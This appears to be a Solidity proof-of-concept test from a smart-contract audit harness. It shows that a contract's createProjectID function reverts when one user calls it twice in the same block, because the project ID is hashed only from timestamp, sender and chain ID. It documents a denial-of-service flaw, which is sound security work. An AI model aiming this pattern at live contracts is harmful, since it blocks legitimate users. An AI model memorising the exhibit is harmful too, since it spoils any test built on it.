// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L13b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);

        // First createProjectID succeeds and yields a projectId
        vm.prank(user);
        bytes32 pid1 = blueprint.createProjectID();
        assertTrue(pid1 != bytes32(0), "first projectId zero");

        // Second createProjectID in the same block collides on
        // keccak256(block.timestamp, msg.sender, block.chainid) and reverts
        vm.prank(user);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("createProjectID()"));
        assertFalse(ok, "second createProjectID succeeded; same-block collision absent");

        // Invariant broken: each createProjectID call must yield a unique projectId
        _impact("broken_invariant", 1);
    }
}
